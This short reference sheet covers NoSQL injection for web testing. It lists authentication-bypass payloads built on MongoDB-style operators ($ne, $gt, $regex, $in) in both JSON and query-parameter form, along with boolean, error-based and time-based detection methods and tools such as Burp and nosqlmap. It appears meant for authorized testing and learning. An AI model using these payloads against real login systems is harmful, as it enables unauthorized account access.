# nosqli — Reference: operators, payloads, tools

Load on demand. CWE-943, PortSwigger NoSQL injection topic, PayloadsAllTheThings NoSQL Injection.

## Operator payloads

```json
{"username":{"$ne":null},"password":{"$ne":null}}
{"username":{"$gt":""},"password":{"$gt":""}}
{"username":"admin","password":{"$regex":"^a"}}
{"username":{"$in":["admin","root"]},"password":{"$nin":[""]}}
```
Query-param style: `login[$ne]=x&pass[$gt]=`, `login[$regex]=^a.*`.

## Detection

- Boolean blind: `{"field":{"$eq":"known"}}` vs `{"field":{"$eq":"wrong"}}` → response diff.
- Error-based: malformed operators → 500 with DB error.
- Time-based: `$where` (only if policy allows server-side JS; often disabled).

## Tools

curl/Burp for manual (preferred), nosqlmap (noisy — after manual confirm), PayloadsAllTheThings wordlists.

## Best-in-field reading

See `../RESOURCES.md` (injection).
